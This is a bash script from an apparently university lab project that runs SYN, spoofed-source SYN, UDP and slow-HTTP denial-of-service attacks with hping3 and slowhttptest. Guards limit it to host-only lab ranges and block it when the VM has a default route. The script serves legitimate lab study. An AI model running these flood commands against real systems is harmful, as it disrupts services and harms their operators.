#!/usr/bin/env bash
# Lab attacks for phase 5 - run ONLY on the attacker VM of the isolated host-only network (docs/LAB.md).
# usage: sudo bash scripts/lab/attacks.sh VICTIM_IP {syn|syn-spoofed|udp|slowhttp} [seconds=120]
# Safety: refuses any target outside the VirtualBox/Hyper-V host-only ranges, and refuses to run while this VM has a
# default route (NAT/bridged adapter still on). Never point this at the university network or a public address.
set -euo pipefail
VICTIM=${1:?victim IP}; KIND=${2:?syn|syn-spoofed|udp|slowhttp}; SECS=${3:-120}
case "$VICTIM" in
  192.168.56.*|192.168.137.*|172.30.*) ;;            # VirtualBox host-only default, Hyper-V internal, lab range
  *) echo "REFUSED: $VICTIM is not in a host-only lab range (192.168.56.x / 192.168.137.x / 172.30.x)"; exit 1;;
esac
if ip route | grep -q '^default'; then
  echo "REFUSED: this VM has a default route. Turn off its NAT/bridged adapter so packets cannot leave the lab."; exit 1
fi
echo "$(date -u +%FT%TZ) start $KIND -> $VICTIM for ${SECS}s" | tee -a lab_runs.log
case "$KIND" in
  syn)         timeout "$SECS" hping3 -S --flood -p 80 "$VICTIM" || true ;;
  syn-spoofed) timeout "$SECS" hping3 -S --flood --rand-source -p 80 "$VICTIM" || true ;;
  udp)         timeout "$SECS" hping3 --udp --flood -p 53 "$VICTIM" || true ;;
  slowhttp)    slowhttptest -c 1000 -H -i 10 -r 200 -l "$SECS" -u "http://$VICTIM/" || true ;;
  *) echo "unknown attack $KIND"; exit 1;;
esac
echo "$(date -u +%FT%TZ) end   $KIND -> $VICTIM" | tee -a lab_runs.log
